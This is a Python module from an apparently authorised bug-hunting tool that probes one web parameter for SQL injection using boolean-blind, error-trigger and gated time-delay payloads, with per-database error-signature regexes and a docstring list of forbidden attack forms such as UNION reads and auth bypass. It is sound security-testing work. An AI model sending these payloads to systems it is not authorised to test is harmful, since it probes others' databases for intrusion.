"""sqli_probe — deterministic, BENIGN SQL-injection *injectability* test (WSTG-INPV-05, CWE-89).

Given one parameter on an in-scope endpoint, it proves — by a DIFFERENTIAL, decided by CODE
from captured evidence — that the parameter reaches a SQL query unsafely. It NEVER extracts
data: the whole point is to demonstrate injectability with inert, data-free payloads and let a
human take it further.

Three signals, cycled through context variants (string-quote / numeric / comment styles) so a
per-level filter is beaten the way the xss probe escalates (``facts.variant_used`` +
``facts.signal_type``):

1. **Boolean-blind** — a TRUE payload (string context ``1' AND '1'='1``) must make the page
   look like the benign BASELINE, while a FALSE payload (``1' AND '1'='2``) must diverge from
   it. Confirmed only when TRUE ≈ baseline AND FALSE ≠ baseline AND TRUE ≠ FALSE, and the whole
   pair reproduces over ``_BOOLEAN_TRIALS`` independent trials (a one-off coincidence on a
   flaky page is rejected).
2. **Error-based** — a syntax-breaking payload (a stray ``'``) makes a KNOWN per-engine SQL
   error signature appear that was ABSENT from the baseline (a page that always shows a SQL
   error is not a finding).

A finding requires >= 1 of those two signals, reproducible, absent from the baseline.

3. **Time-based (optional, gated)** — only when ``enable_timing`` is set (the CLI's
   ``--enable-timing``; OFF by default because it loads the server). ONE bounded ``SLEEP`` (<= 3s)
   is sent; confirmed only when the sleep payload is slow AND a ``SLEEP(0)`` control is fast AND
   the baseline is fast (so a uniformly-slow host is not mistaken for a time-based injection).

INTERDITS (benign-by-construction; the probe emits NONE of these and the reviewer blocks any
armed payload in the repo):
- no ``UNION SELECT`` to read columns/values;
- no reading ``information_schema`` / ``pg_catalog`` / ``sqlite_master``, no table or row dump;
- no authentication-bypass payload that actually LOGS IN (e.g. ``' OR '1'='1'-- `` on a login);
- no stacked/piped queries (no ``;`` second statement);
- nothing destructive or state-changing: no ``DROP`` / ``UPDATE`` / ``DELETE`` / ``INSERT`` /
  ``INTO OUTFILE`` / ``LOAD_FILE``.

Only inert boolean predicates (``AND 1=1`` / ``AND 1=2``), a syntax-breaking quote, and (gated)
a bounded ``SLEEP`` are ever sent. The raw request/response of the baseline and every attempt
are written to disk as evidence; the summary/facts never carry a token.
"""

from __future__ import annotations

import html
import random
import re
import time
from collections.abc import Callable, Sequence
from dataclasses import dataclass
from difflib import SequenceMatcher
from typing import Any
from urllib.parse import quote, urlencode, urlsplit, urlunsplit

from bughunter.security import ScopeGuard
from bughunter.security.policy import TestCategory

from ..base import RunCtx, SessionStore, ToolResult, cap_summary, write_raw
from ..http import HttpClient, HttpResponse
from ..safety import redact_observation_text

# A benign, non-injecting base value that returns a normal row on a typical id sink. The
# differential is measured against the response to THIS value.
_BASE_VALUE = "1"

# Two independent boolean TRUE/FALSE pairs must BOTH confirm: a single differential can be a
# coincidence on a flaky page. (Load-bearing; a mutation test drops this to 1 and shows a
# flaky server then produces a false positive.)
_BOOLEAN_TRIALS = 2

# Response-body similarity threshold (character-level ratio). >= this ⇒ "same page".
_SIM_THRESHOLD = 0.95

# Only strip a reflected injected value from a body before comparing when it is distinctive
# enough that removing it cannot mangle the page (never strip a bare "1").
_MIN_STRIP_LEN = 4

# A bounded sleep for the (gated) time-based signal, in seconds. Clamped to <= _MAX_SLEEP.
_DEFAULT_SLEEP_SECONDS = 2.0
_MAX_SLEEP_SECONDS = 3.0


@dataclass(frozen=True)
class SqlVariant:
    """One injection context: its boolean TRUE/FALSE differential payloads.

    ``true_payload`` should make the query still match the baseline row (``AND 1=1``);
    ``false_payload`` should make it match nothing (``AND 1=2``). Benign predicates only —
    never ``OR 1=1`` (which would return all rows / bypass auth), never a data read.
    """

    label: str
    true_payload: str
    false_payload: str


def build_variants() -> list[SqlVariant]:
    """Benign boolean-differential variants, simplest → most filter-evasive.

    The first variant whose differential (or the shared error probe) confirms wins, so a
    filter that breaks one context but not another is still caught (echelonnement).
    """
    return [
        # Single-quote string context, quotes balanced by the trailing '1'/'2' literal.
        SqlVariant("string", "1' AND '1'='1", "1' AND '1'='2"),
        # Numeric / unquoted context: AND-based differential (NOT `OR 1=1` — benign only).
        SqlVariant("numeric", "1 AND 1=1", "1 AND 1=2"),
        # String context closed then commented out with `-- -` (SQL line comment + space).
        SqlVariant("comment-dash", "1' AND 1=1-- -", "1' AND 1=2-- -"),
        # String context commented out with MySQL `#`.
        SqlVariant("comment-hash", "1' AND 1=1#", "1' AND 1=2#"),
    ]


# Syntax-breaking payloads for the error signal (a stray quote; plus a parenthesised context).
# None reads or changes data — they only make a vulnerable parser emit a SQL error.
_ERROR_PAYLOADS: tuple[str, ...] = ("1'", "1')")


# Known per-DBMS error signatures (regex). A match proves the input reached the SQL parser and
# broke its syntax. Kept SQL-specific so a generic app error page does not match.
_ERROR_SIGNATURES: tuple[tuple[str, re.Pattern[str]], ...] = (
    ("mysql", re.compile(
        r"SQL syntax.*MySQL|You have an error in your SQL syntax|MySqlException|"
        r"valid MySQL result|com\.mysql\.jdbc|check the manual that corresponds to your "
        r"(?:MySQL|MariaDB) server version|MariaDB server",
        re.IGNORECASE)),
    ("postgresql", re.compile(
        r"PostgreSQL.*ERROR|pg_query\(\)|PSQLException|org\.postgresql|"
        r"unterminated quoted string at or near|syntax error at or near",
        re.IGNORECASE)),
    ("mssql", re.compile(
        r"Microsoft SQL Server|ODBC SQL Server Driver|SQLServerException|"
        r"Unclosed quotation mark after the character string|Incorrect syntax near|"
        r"System\.Data\.SqlClient",
        re.IGNORECASE)),
    ("oracle", re.compile(
        r"\bORA-\d{5}\b|Oracle error|Oracle.*Driver|quoted string not properly terminated|"
        r"\bPLS-\d+\b",
        re.IGNORECASE)),
    ("sqlite", re.compile(
        r"SQLite/JDBCDriver|SQLite\.Exception|sqlite3\.OperationalError|"
        r"\[SQLITE_ERROR\]|unrecognized token:|near \".*\": syntax error",
        re.IGNORECASE)),
)


def error_signature(text: str) -> str | None:
    """Return the DBMS label of the first known SQL-error signature in ``text``, else None.

    Load-bearing: this is what distinguishes a genuine SQL parser error from arbitrary page
    text. It is deliberately SQL-specific (no bare ``error``), so a normal app error page is
    not mistaken for an injection.
    """
    for engine, rx in _ERROR_SIGNATURES:
        if rx.search(text):
            return engine
    return None


def error_signal(attempt_body: str, baseline_body: str) -> str | None:
    """DBMS label iff a SQL error is in the ATTEMPT **and absent from the BASELINE**.

    The baseline-absence check is the guard that stops a page which ALWAYS shows a SQL error
    from being reported as an injection (a mutation test drops it and shows the false
    positive). No signature, or a pre-existing one, ⇒ no error signal.
    """
    sig = error_signature(attempt_body)
    if sig is None:
        return None
    if error_signature(baseline_body) is not None:
        return None  # the error pre-exists the injection ⇒ not injection-caused
    return sig


def _normalize(body: str, injected: str) -> str:
    """Collapse whitespace and remove a DISTINCTIVE reflected injected value for comparison.

    A short value (a bare ``1``) is never stripped — removing it would mangle the page. A
    distinctive payload (and its URL/HTML-escaped forms) is removed so the mere REFLECTION of
    the differing payloads does not make two otherwise-identical pages look different.
    """
    text = body
    if len(injected) >= _MIN_STRIP_LEN:
        for form in (injected, quote(injected), html.escape(injected)):
            text = text.replace(form, "")
    return " ".join(text.split())


def similar(a: str, b: str) -> bool:
    """True iff two (already-normalized) bodies are near-identical.

    Load-bearing for the boolean signal: TRUE must be ``similar`` to baseline and FALSE must
    NOT be. A mutation test swaps this for a mutant that calls everything similar and shows the
    FALSE-divergence guard then collapses.
    """
    return SequenceMatcher(None, a, b).ratio() >= _SIM_THRESHOLD


def boolean_trial(true_norm: str, false_norm: str, base_norm: str) -> bool:
    """One boolean-blind trial: TRUE ≈ baseline, FALSE ≠ baseline, and TRUE ≠ FALSE.

    All three must hold. TRUE≈baseline alone could be a static page; FALSE≠baseline alone could
    be reflection noise; requiring the pair (and reproduction across trials) is what makes the
    differential trustworthy.
    """
    return (
        similar(true_norm, base_norm)
        and not similar(false_norm, base_norm)
        and not similar(true_norm, false_norm)
    )


def timing_signal(base_ms: int, control_ms: int, sleep_ms: int, sleep_seconds: float) -> bool:
    """True iff the sleep payload is slow AND the SLEEP(0) control and baseline are both fast.

    Thresholds are relative to the requested sleep so the same logic holds for a 2s production
    sleep and a small test sleep. The control-fast and baseline-fast guards stop a uniformly
    slow host from being mistaken for a time-based injection (each is mutation-tested).
    """
    slow = sleep_seconds * 1000.0 * 0.6
    fast = sleep_seconds * 1000.0 * 0.5
    return sleep_ms >= slow and control_ms < fast and base_ms < fast


class SqliProbe:
    """Prove SQL-injection INJECTABILITY on one parameter — benign differential, no data read."""

    name = "sqli_probe"
    # Active injection against an authorised test target (not a passive read). SQLi here is
    # read-only (SELECT-context boolean/error/timing only); the category reflects payloads sent.
    category: TestCategory = "ACTIVE_SCANNING"

    def __init__(
        self,
        http: HttpClient,
        sessions: SessionStore,
        *,
        rng: random.Random | None = None,
        sleep_seconds: float = _DEFAULT_SLEEP_SECONDS,
        monotonic: Callable[[], float] = time.monotonic,
    ) -> None:
        self._http = http
        self._sessions = sessions
        self._rng = rng if rng is not None else random.Random()
        # Bounded by construction (server-load cap for the gated timing signal).
        self._sleep_seconds = max(0.0, min(float(sleep_seconds), _MAX_SLEEP_SECONDS))
        self._monotonic = monotonic

    # -- request helpers ------------------------------------------------------

    def _headers(self, identity: object | None) -> dict[str, str]:
        if not identity:
            return {}
        return dict(self._sessions.get(str(identity)).headers)

    def _send(
        self, method: str, url: str, param: str, value: str,
        headers: dict[str, str], extra: dict[str, str],
    ) -> HttpResponse:
        if method == "GET":
            # ``mutating=True`` only disables the guard's action-shaped-URL rejection for this
            # deliberate injection; scope, exclusions, category and rate limit stay enforced.
            return self._http.request(
                "GET", _inject_url(url, param, value, extra), self.category,
                headers=headers, mutating=True,
            )
        body = urlencode([*extra.items(), (param, value)]).encode("utf-8")
        hdrs = {**headers, "Content-Type": "application/x-www-form-urlencoded"}
        return self._http.request(
            method, url, self.category, headers=hdrs, mutating=True, content=body,
        )

    def _timed_send(
        self, method: str, url: str, param: str, value: str,
        headers: dict[str, str], extra: dict[str, str],
    ) -> tuple[HttpResponse, int]:
        started = self._monotonic()
        resp = self._send(method, url, param, value, headers, extra)
        return resp, int((self._monotonic() - started) * 1000)

    # -- run ------------------------------------------------------------------

    def run(self, args: dict[str, Any], guard: ScopeGuard, ctx: RunCtx) -> ToolResult:
        del guard  # the injected HttpClient holds the authoritative guard
        url_arg = args.get("url")
        param_arg = args.get("param")
        if not url_arg or not param_arg:
            raise ValueError("sqli_probe requires non-empty 'url' and 'param'")
        url = str(url_arg)
        param = str(param_arg)
        method = str(args.get("method", "GET")).upper()
        identity = args.get("identity")
        headers = self._headers(identity)
        enable_timing = bool(args.get("enable_timing", False))
        extra_raw = args.get("extra_params") or {}
        extra = (
            {str(k): str(v) for k, v in extra_raw.items()}
            if isinstance(extra_raw, dict)
            else {}
        )
        # The injected param always wins and is sent exactly once.
        extra.pop(param, None)

        # Baseline: the benign value. Every signal is measured against THIS response.
        r_base, base_ms = self._timed_send(method, url, param, _BASE_VALUE, headers, extra)
        base_body = _body_text(r_base)
        base_norm = _normalize(base_body, _BASE_VALUE)
        base_has_error = error_signature(base_body) is not None

        dumps = [_dump(f"baseline ({method})", method, url, param, _BASE_VALUE, extra, r_base)]
        attempts: list[str] = []
        last_status = r_base.status

        confirmed = False
        signal_type: str | None = None
        variant_used: str | None = None
        engine: str | None = None

        # --- error + boolean signals, per variant (simplest -> most evasive) -------------
        for variant in build_variants():
            if confirmed:
                break
            # Error signal: a syntax-breaker makes a known SQL error appear (absent from base).
            for epayload in _ERROR_PAYLOADS:
                resp = self._send(method, url, param, epayload, headers, extra)
                last_status = resp.status
                body = _body_text(resp)
                sig = error_signal(body, base_body)
                attempts.append(f"{variant.label}/err({epayload}):{resp.status}:{sig or 'n'}")
                dumps.append(_dump(
                    f"inject [{variant.label}/error]", method, url, param, epayload, extra, resp
                ))
                if sig is not None:
                    confirmed, signal_type, variant_used, engine = True, "error", variant.label, sig
                    break
            if confirmed:
                break

            # Boolean signal: TRUE≈baseline, FALSE≠baseline, reproduced over N trials.
            all_trials_ok = _BOOLEAN_TRIALS > 0
            for _trial in range(_BOOLEAN_TRIALS):
                rt = self._send(method, url, param, variant.true_payload, headers, extra)
                rf = self._send(method, url, param, variant.false_payload, headers, extra)
                last_status = rf.status
                t_norm = _normalize(_body_text(rt), variant.true_payload)
                f_norm = _normalize(_body_text(rf), variant.false_payload)
                ok = boolean_trial(t_norm, f_norm, base_norm)
                attempts.append(
                    f"{variant.label}/bool#{_trial}:{rt.status}/{rf.status}:{'Y' if ok else 'n'}"
                )
                dumps.append(_dump(
                    f"inject [{variant.label}/true#{_trial}]", method, url, param,
                    variant.true_payload, extra, rt,
                ))
                dumps.append(_dump(
                    f"inject [{variant.label}/false#{_trial}]", method, url, param,
                    variant.false_payload, extra, rf,
                ))
                if not ok:
                    all_trials_ok = False
                    break
            if all_trials_ok:
                confirmed, signal_type, variant_used = True, "boolean", variant.label

        # --- time-based signal (optional, gated, ONE bounded sleep) ----------------------
        timing_attempted = False
        if enable_timing and not confirmed and self._sleep_seconds > 0:
            timing_attempted = True
            n = self._sleep_seconds
            sleep_payload = f"1' AND SLEEP({_fmt_seconds(n)})-- -"
            control_payload = "1' AND SLEEP(0)-- -"
            r_ctrl, ctrl_ms = self._timed_send(method, url, param, control_payload, headers, extra)
            r_sleep, sleep_ms = self._timed_send(method, url, param, sleep_payload, headers, extra)
            last_status = r_sleep.status
            dumps.append(_dump("inject [timing/control SLEEP(0)]", method, url, param,
                               control_payload, extra, r_ctrl))
            dumps.append(_dump("inject [timing/sleep]", method, url, param,
                               sleep_payload, extra, r_sleep))
            attempts.append(
                f"timing:base={base_ms}ms ctrl={ctrl_ms}ms sleep={sleep_ms}ms (n={n}s)"
            )
            if timing_signal(base_ms, ctrl_ms, sleep_ms, n):
                confirmed, signal_type = True, "timing"
                variant_used, engine = "timing", "time-based"

        evidence = "\n\n".join(dumps)
        response_ref = write_raw(ctx, self.name, evidence, "http")
        co_fields = ",".join(sorted(extra)) or "(none)"
        request_ref = write_raw(
            ctx, self.name,
            f"{method} {url} param={param} as {identity or '(anonymous)'} "
            f"co-fields=[{co_fields}] timing={'on' if enable_timing else 'off'}: BENIGN "
            f"SQL-injection injectability test — boolean differential (AND 1=1 / AND 1=2), "
            f"error-trigger (stray quote), and (gated) one bounded SLEEP. NO data extraction, "
            f"no UNION, no information_schema, no auth bypass, no stacked/destructive queries.",
            "txt",
        )
        diff = (
            f"baseline={r_base.status} base_has_error={base_has_error}; "
            f"attempts=[{' '.join(attempts)}]; confirmed={confirmed} "
            f"signal_type={signal_type or '-'} variant_used={variant_used or '-'} "
            f"engine={engine or '-'}"
        )
        facts: dict[str, Any] = {
            "confirmed": confirmed,
            "signal_type": signal_type,
            "variant_used": variant_used,
            "engine": engine,
            "timing_attempted": timing_attempted,
            "captured": True,
            "status": last_status,
            "diff": diff,
            "request_ref": request_ref,
            "response_ref": response_ref,
        }
        verdict = (
            f"SQL INJECTION CONFIRMED ({signal_type} signal, variant {variant_used}"
            + (f", {engine}" if engine else "")
            + ")"
            if confirmed
            else "no injectability proven (no reproducible differential, no SQL error signature)"
        )
        summary, truncated = cap_summary(
            redact_observation_text(f"sqli_probe {url} [{param}]: {verdict}\n{diff}"), ctx
        )
        return ToolResult(
            tool=self.name, summary=summary, facts=facts, raw_ref=response_ref,
            truncated=truncated,
        )


def _fmt_seconds(n: float) -> str:
    """Format the sleep argument: an int when whole (``SLEEP(2)``), else a short float."""
    return str(int(n)) if float(n).is_integer() else f"{n:g}"


def _inject_url(url: str, param: str, value: str, extra: dict[str, str]) -> str:
    """Return ``url`` with query ``param`` set to ``value`` plus any co-required ``extra``."""
    parts = urlsplit(url)
    drop = {param, *extra}
    kept = [(k, v) for k, v in _parse_query(parts.query) if k not in drop]
    kept.extend(extra.items())
    kept.append((param, value))
    query = urlencode(kept, quote_via=quote)
    return urlunsplit((parts.scheme, parts.netloc, parts.path, query, parts.fragment))


def _parse_query(query: str) -> list[tuple[str, str]]:
    from urllib.parse import parse_qsl

    return parse_qsl(query, keep_blank_values=True)


def _body_text(resp: HttpResponse) -> str:
    return resp.body.decode("utf-8", errors="replace")


def _dump(
    label: str, method: str, url: str, param: str, value: str,
    extra: dict[str, str], resp: HttpResponse,
) -> str:
    head = f"# {label}: {method} {url} [{param}] -> {resp.status} {resp.reason}\n"
    head += f"injected-value: {value!r}\n"
    if extra:
        head += f"co-fields: {extra!r}\n"
    head += "\n".join(f"{k}: {v}" for k, v in resp.headers.items())
    return redact_observation_text(f"{head}\n\n{_body_text(resp)}")


__all__: Sequence[str] = (
    "SqliProbe",
    "SqlVariant",
    "build_variants",
    "boolean_trial",
    "error_signal",
    "error_signature",
    "similar",
    "timing_signal",
)
